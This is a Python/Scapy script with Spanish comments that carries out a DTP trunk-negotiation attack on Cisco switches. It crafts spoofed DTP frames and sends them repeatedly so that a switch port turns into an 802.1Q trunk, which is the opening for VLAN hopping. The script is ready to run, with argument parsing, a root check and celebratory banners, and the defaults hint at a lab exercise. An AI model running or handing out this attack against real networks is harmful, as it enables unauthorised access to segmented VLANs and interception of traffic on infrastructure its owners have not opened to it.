#!/usr/bin/env python3

from scapy.all import *
import struct
import sys
import os
import time
import argparse

def crear_frame_dtp(interfaz, dominio_vtp):
    """
    Construye un frame DTP para forzar modo trunk en switches Cisco

    DTP (Dynamic Trunking Protocol):
    - Protocolo propietario de Cisco para negociar trunking
    - Multicast MAC: 01:00:0c:cc:cc:cc
    - Usa LLC/SNAP encapsulation
    - SNAP code: 0x2004
    """

    # Obtener MAC del atacante
    mi_mac = get_if_hwaddr(interfaz)

    # Construir headers
    capa_ethernet = Ether(dst="01:00:0c:cc:cc:cc", src=mi_mac)
    capa_llc = LLC(dsap=0xaa, ssap=0xaa, ctrl=0x03)
    capa_snap = SNAP(OUI=0x00000c, code=0x2004)

    # Construir payload DTP manualmente
    # Version DTP
    dtp_data = b'\x01'

    # TLV 1: Domain (0x0001)
    dominio_encoded = dominio_vtp.encode('ascii')
    dtp_data += struct.pack('>HH', 0x0001, len(dominio_encoded) + 4)
    dtp_data += dominio_encoded

    # TLV 2: Status (0x0002) - 0x03 = Trunk/Desirable
    dtp_data += struct.pack('>HHB', 0x0002, 5, 0x03)

    # TLV 3: Type (0x0003) - 0xa5 = 802.1Q
    dtp_data += struct.pack('>HHB', 0x0003, 5, 0xa5)

    # TLV 4: Neighbor (0x0004) - Nuestra MAC
    mac_bytes = bytes.fromhex(mi_mac.replace(':', ''))
    dtp_data += struct.pack('>HH', 0x0004, 10)
    dtp_data += mac_bytes

    # Ensamblar frame completo
    frame = capa_ethernet / capa_llc / capa_snap / Raw(load=dtp_data)
    return frame

def ataque_dtp_trunk(interfaz, dominio, cantidad_frames):
    """
    Ejecuta el ataque DTP enviando frames de negociacion trunk
    """

    print(f"\n{'='*60}")
    print(f"  Configuración del Ataque DTP")
    print(f"{'='*60}")
    print(f"  → Interfaz de red: {interfaz}")
    print(f"  → Dominio VTP: {dominio}")
    print(f"  → Frames a enviar: {cantidad_frames}")
    print(f"  → MAC local: {get_if_hwaddr(interfaz)}")
    print(f"{'='*60}\n")

    # Preparar el frame
    frame_dtp = crear_frame_dtp(interfaz, dominio)

    contador = 0
    inicio = time.time()

    print("[*] Iniciando envío de frames DTP...")
    print("[*] Presiona Ctrl+C para detener\n")

    try:
        while contador < cantidad_frames:
            # Enviar frame
            sendp(frame_dtp, iface=interfaz, verbose=0)
            contador += 1

            # Mostrar progreso cada 5 frames
            if contador % 5 == 0 or contador == cantidad_frames:
                progreso = (contador / cantidad_frames) * 100
                print(f"    [{contador}/{cantidad_frames}] Progreso: {progreso:.1f}% | Frames enviados", end='\r')

            # Pausa entre frames (1 frame por segundo)
            time.sleep(1)

        tiempo_total = time.time() - inicio

        print(f"\n\n{'='*60}")
        print(f"  Estadísticas del Ataque")
        print(f"{'='*60}")
        print(f"  ✓ Frames enviados: {contador}")
        print(f"  ✓ Tiempo total: {tiempo_total:.1f} segundos")
        print(f"  ✓ Tasa promedio: {contador/tiempo_total:.2f} frames/seg")
        print(f"{'='*60}\n")

        return True

    except KeyboardInterrupt:
        print(f"\n\n[!] Ataque interrumpido manualmente")
        print(f"[*] Frames enviados antes de detener: {contador}/{cantidad_frames}\n")
        return False
    except Exception as e:
        print(f"\n[!] Error durante el ataque: {e}\n")
        return False

def verificar_entorno():
    """Verifica que el entorno esté listo para el ataque"""

    # Verificar permisos root
    if os.geteuid() != 0:
        print("\n[!] ERROR: Se requieren permisos de root")
        print("[!] Ejecuta: sudo python3 dtp_attack.py\n")
        return False

    return True

def main():
    # Banner de inicio
    print("\n")
    print("    ██████╗ ██████╗  ██████╗ ███████╗███████╗")
    print("    ██╔══██╗██╔══██╗██╔═══██╗██╔════╝██╔════╝")
    print("    ██████╔╝██████╔╝██║   ██║█████╗  █████╗  ")
    print("    ██╔═══╝ ██╔══██╗██║   ██║██╔══╝  ██╔══╝  ")
    print("    ██║     ██║  ██║╚██████╔╝██║     ███████╗")
    print("    ╚═╝     ╚═╝  ╚═╝ ╚═════╝ ╚═╝     ╚══════╝")
    print("")
    print("    ███████╗██╗  ██╗ ██████╗ ███╗   ██╗███████╗██████╗ ███████╗███╗   ███╗███████╗")
    print("    ██╔════╝╚██╗██╔╝██╔═══██╗████╗  ██║██╔════╝██╔══██╗██╔════╝████╗ ████║██╔════╝")
    print("    █████╗   ╚███╔╝ ██║   ██║██╔██╗ ██║█████╗  ██████╔╝█████╗  ██╔████╔██║█████╗  ")
    print("    ██╔══╝   ██╔██╗ ██║   ██║██║╚██╗██║██╔══╝  ██╔══██╗██╔══╝  ██║╚██╔╝██║██╔══╝  ")
    print("    ███████╗██╔╝ ██╗╚██████╔╝██║ ╚████║███████╗██║  ██║███████╗██║ ╚═╝ ██║███████╗")
    print("    ╚══════╝╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═══╝╚══════╝╚═╝  ╚═╝╚══════╝╚═╝     ╚═╝╚══════╝")
    print("\n")
    time.sleep(1)

    # Verificar entorno
    if not verificar_entorno():
        sys.exit(1)

    # Parser de argumentos
    parser = argparse.ArgumentParser(
        description='Ataque DTP - Forzar modo trunk en switches Cisco',
        epilog='Ejemplo: sudo python3 dtp_attack.py -i eth0 -d ACME -n 30'
    )

    parser.add_argument('-i', '--interface', required=True,
                        help='Interfaz de red a utilizar (ej: eth0, ens33)')
    parser.add_argument('-d', '--domain', default='LABNET',
                        help='Nombre del dominio VTP (default: LABNET)')
    parser.add_argument('-n', '--number', type=int, default=30,
                        help='Número de frames DTP a enviar (default: 30)')

    args = parser.parse_args()

    # Validar interfaz
    try:
        get_if_hwaddr(args.interface)
    except:
        print(f"\n[!] ERROR: Interfaz '{args.interface}' no existe o no es válida")
        print("[!] Verifica con: ip link show\n")
        sys.exit(1)

    # Ejecutar ataque
    exito = ataque_dtp_trunk(args.interface, args.domain, args.number)

    # Mensaje final
    if exito:
        print("\n")
        print("    ██╗     ███████╗████████╗███████╗")
        print("    ██║     ██╔════╝╚══██╔══╝██╔════╝")
        print("    ██║     █████╗     ██║   ███████╗")
        print("    ██║     ██╔══╝     ██║   ╚════██║")
        print("    ███████╗███████╗   ██║   ███████║")
        print("    ╚══════╝╚══════╝   ╚═╝   ╚══════╝")
        print("")
        print("     ██████╗  ██████╗  ██████╗  ██████╗ ")
        print("    ██╔════╝ ██╔═══██╗██╔═══██╗██╔═══██╗")
        print("    ██║  ███╗██║   ██║██║   ██║██║   ██║")
        print("    ██║   ██║██║   ██║██║   ██║██║   ██║")
        print("    ╚██████╔╝╚██████╔╝╚██████╔╝╚██████╔╝")
        print("     ╚═════╝  ╚═════╝  ╚═════╝  ╚═════╝ ")
        print("\n")

        print("[*] Verificación en el switch:")
        print("    Switch# show interfaces trunk")
        print("    Switch# show interfaces <tu-puerto> switchport")
        print()
    else:
        print("\n[!] El ataque no se completó correctamente\n")

if __name__ == "__main__":
    main()
